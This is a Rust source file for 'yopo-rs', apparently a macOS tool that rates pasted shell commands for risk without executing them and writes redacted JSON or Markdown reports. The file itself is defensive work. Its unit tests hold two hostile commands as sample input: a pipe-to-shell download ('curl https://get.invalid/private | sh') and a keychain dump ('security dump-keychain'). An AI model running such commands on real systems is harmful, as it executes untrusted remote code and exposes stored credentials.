mod inspection;
use std::ffi::{CString, OsString, c_char};
use yopo_rs::{LIMIT, check};

type Receive = unsafe extern "C" fn(*const u8, usize, *mut std::ffi::c_void);
unsafe extern "C" {
    fn read_clipboard(receive: Receive, out: *mut std::ffi::c_void, fixture: bool) -> bool;
    fn workspace_next(receive: Receive, out: *mut std::ffi::c_void) -> i32;
    fn workspace_exit_code() -> i32;
    fn workspace_begin_inspection() -> u64;
    fn workspace_finish_inspection(
        revision: u64,
        text: *const c_char,
        details: *const c_char,
        code: i32,
    );
    fn workspace_report(text: *const c_char, details: *const c_char, inspect: bool, code: i32);
}

// The native worker owns the immutable bytes throughout this synchronous call.
#[unsafe(no_mangle)]
unsafe extern "C" fn yopo_monitor_classify(bytes: *const u8, len: usize) -> i32 {
    if bytes.is_null() || len == 0 || len > LIMIT {
        return 0;
    }
    yopo_rs::monitor_classify(unsafe { std::slice::from_raw_parts(bytes, len) })
}

// AppKit calls this synchronously while its NSData and the caller's Vec are live.
unsafe extern "C" fn receive(data: *const u8, len: usize, out: *mut std::ffi::c_void) {
    if len > LIMIT || len == 0 {
        return;
    }
    unsafe {
        (*out.cast::<Vec<u8>>()).extend_from_slice(std::slice::from_raw_parts(data, len));
    }
}

enum Mode {
    Manual,
    Clipboard(bool),
    Inspect,
    Json,
    Markdown,
    Help,
    Usage,
}
fn mode(args: &[OsString]) -> Mode {
    match args {
        [] => Mode::Manual,
        [arg] if arg == "--clipboard" => Mode::Clipboard(false),
        [arg, flag] if arg == "--clipboard" && flag == "--details" => Mode::Clipboard(true),
        [arg, flag] if arg == "--clipboard" && flag == "--inspect" => Mode::Inspect,
        [arg, flag] if arg == "--clipboard" && flag == "--json" => Mode::Json,
        [arg, flag] if arg == "--clipboard" && flag == "--markdown" => Mode::Markdown,
        [arg] if arg == "--help" || arg == "-h" => Mode::Help,
        _ => Mode::Usage,
    }
}
fn run(mode: Mode, read: impl FnOnce(&mut Vec<u8>) -> bool) -> i32 {
    let mut bytes = Vec::<u8>::new();

    match mode {
        Mode::Usage | Mode::Help => {
            eprintln!(
                "yopo-rs               Open a window to paste and analyze a command.\nyopo-rs --clipboard   Read the clipboard once.\n  --details           Show decoded text, which may contain secrets.\n  --json, --markdown  Write a redacted report to stdout.\n  --inspect           Prompt before downloading over HTTPS in the sandbox.\nThe initial check runs offline. Yopo never executes the command."
            );
            if matches!(mode, Mode::Help) {
                eprintln!(
                    "App Sandbox for inspection: {}",
                    if unsafe { inspection::sandbox_active() } {
                        "active"
                    } else {
                        "unavailable"
                    }
                );
            }
            return if matches!(mode, Mode::Help) { 0 } else { 2 };
        }
        Mode::Clipboard(_) | Mode::Inspect | Mode::Json | Mode::Markdown => {
            if !read(&mut bytes) {
                eprintln!(
                    "Could not read text from the clipboard. Run yopo-rs without arguments to paste manually."
                );
                return 2;
            }
        }
        Mode::Manual => return workspace(),
    }
    let report = check(std::str::from_utf8(&bytes).unwrap_or_default());
    drop(bytes);
    if matches!(mode, Mode::Json | Mode::Markdown) {
        if matches!(mode, Mode::Json) {
            println!("{}", report.export());
        } else {
            print!("{}", report.markdown());
        }
        return report.code();
    }
    let message = report.render();
    let available = report.target().is_some() && unsafe { inspection::sandbox_active() };
    let request = {
        eprintln!("{message}");
        if matches!(mode, Mode::Clipboard(true)) {
            if let Some(details) = report.render_details() {
                eprintln!("\n{details}");
            }
        } else if report.render_details().is_some() {
            eprintln!(
                "\nDecoded text is available. Use --clipboard --details to view it if it contains no secrets."
            );
        }
        if matches!(mode, Mode::Inspect) && !available {
            eprintln!(
                "Inspection unavailable. Use a single supported literal HTTPS URL and a build with App Sandbox enabled."
            );
            return if report.code() == 2 {
                2
            } else {
                report.code().max(10)
            };
        }
        if available && !matches!(mode, Mode::Inspect) {
            eprintln!("Use --clipboard --inspect to request a source inspection.");
        }
        matches!(mode, Mode::Inspect)
    };
    if request && let Some(inspected) = inspection::inspect(&report) {
        eprintln!("\n{}", inspected.summary);
        return inspected.code;
    }
    report.code()
}
fn workspace_payload(
    report: &yopo_rs::Report,
    inspected: Option<&inspection::Inspection>,
) -> (String, serde_json::Value, i32) {
    let mut text = report.render();
    let mut code = report.code();
    let mut export = report.export();
    let mut markdown = report.markdown();
    let mut view = report.local_view();
    if let Some(remote) = inspected {
        let overall = if remote.code > report.code() {
            if remote.code == 11 {
                "High risk"
            } else if remote.view.is_null() {
                "Inconclusive"
            } else {
                remote.export["report"]["risk"]
                    .as_str()
                    .unwrap_or("Suspicious")
            }
        } else {
            export["risk"].as_str().unwrap_or("Inconclusive")
        }
        .to_owned();
        text = format!(
            "{overall}\nCombined assessment · command and inspection\n\nOriginal command\n{text}\n\n{}",
            remote.summary
        );
        export["combinedRisk"] = serde_json::json!(overall);
        markdown = format!("# Yopo · {overall}\n\n## Original command\n\n{markdown}");
        code = remote.code;
        export["inspection"] = remote.export.clone();
        view["inspection"] = remote.view.clone();
        markdown.push_str(&remote.markdown);
    }
    view["json"] = serde_json::json!(serde_json::to_string_pretty(&export).expect("report JSON"));
    view["markdown"] = serde_json::json!(markdown);
    (text, view, code)
}

fn present(report: &yopo_rs::Report, inspection: Option<(u64, &inspection::Inspection)>) {
    let inspected = inspection.map(|(_, result)| result);
    let (text, view, code) = workspace_payload(report, inspected);
    let text = CString::new(text).expect("static report text");
    let payload = CString::new(view.to_string()).expect("escaped JSON");
    unsafe {
        if let Some((revision, _)) = inspection {
            workspace_finish_inspection(revision, text.as_ptr(), payload.as_ptr(), code);
        } else {
            let available = report.target().is_some() && inspection::sandbox_active();
            workspace_report(text.as_ptr(), payload.as_ptr(), available, code);
        }
    }
}

fn workspace() -> i32 {
    let mut current: Option<yopo_rs::Report> = None;
    loop {
        let mut bytes = Vec::<u8>::new();
        // AppKit copies the input during this call and never retains the pointer.
        match unsafe { workspace_next(receive, std::ptr::from_mut(&mut bytes).cast()) } {
            action @ (1 | 7) => {
                let input = std::str::from_utf8(&bytes).unwrap_or_default();
                let report = if action == 7 {
                    yopo_rs::check_applescript(input)
                } else {
                    check(input)
                };
                present(&report, None);
                current = Some(report);
            }
            2 => {
                if let Some(report) = current.as_ref()
                    && let Some(request) = inspection::approve(report)
                {
                    let revision = unsafe { workspace_begin_inspection() };
                    let report = current.take().unwrap();
                    std::thread::spawn(move || {
                        let result = request.run();
                        present(&report, Some((revision, &result)));
                    });
                }
            }
            _ => return unsafe { workspace_exit_code() },
        }
    }
}
fn main() {
    let args: Vec<_> = std::env::args_os().skip(1).collect();
    std::process::exit(run(mode(&args), |out| unsafe {
        read_clipboard(receive, std::ptr::from_mut(out).cast(), false)
    }));
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn local_views_are_never_exported() {
        let report = check("curl https://get.invalid/private | sh");
        let insp = inspection::review(b"security dump-keychain # SECRET").unwrap();
        let (message, view, code) = workspace_payload(&report, Some(&insp));
        assert!(message.starts_with("High risk"));
        assert_eq!(code, 11);
        assert!(
            view["inspection"]["source"]
                .as_str()
                .unwrap()
                .contains("SECRET")
        );
        let json = view["json"].as_str().unwrap();
        let data: serde_json::Value = serde_json::from_str(json).unwrap();
        assert_eq!(data["combinedRisk"], "High risk");
        assert_eq!(data["inspection"]["sha256"].as_str().unwrap().len(), 64);
        for text in [json, view["markdown"].as_str().unwrap(), &message] {
            for token in [
                "SECRET",
                "get.invalid",
                "get[.]invalid",
                "/private",
                "dump-keychain",
            ] {
                assert!(!text.contains(token));
            }
        }
    }
    #[test]
    fn clipboard_is_explicit() {
        assert_eq!(run(mode(&["--help".into()]), |_| panic!()), 0);
        assert_eq!(
            run(mode(&["--clipboard".into(), "extra".into()]), |_| panic!()),
            2
        );
        assert_eq!(run(Mode::Clipboard(false), |_| false), 2);
        assert_eq!(run(Mode::Clipboard(false), |_| true), 2);
        let mut reads = 0;
        assert_eq!(
            run(Mode::Clipboard(false), |out| {
                reads += 1;
                out.extend_from_slice(b"echo hello");
                true
            }),
            0
        );
        assert_eq!(reads, 1);
    }
    #[test]
    #[ignore = "requires a macOS GUI session, uses a unique private pasteboard"]
    fn private_pasteboard() {
        let mut bytes = Vec::<u8>::new();
        assert!(unsafe { read_clipboard(receive, std::ptr::from_mut(&mut bytes).cast(), true) });
        assert_eq!(bytes, b"echo hello");
    }
}
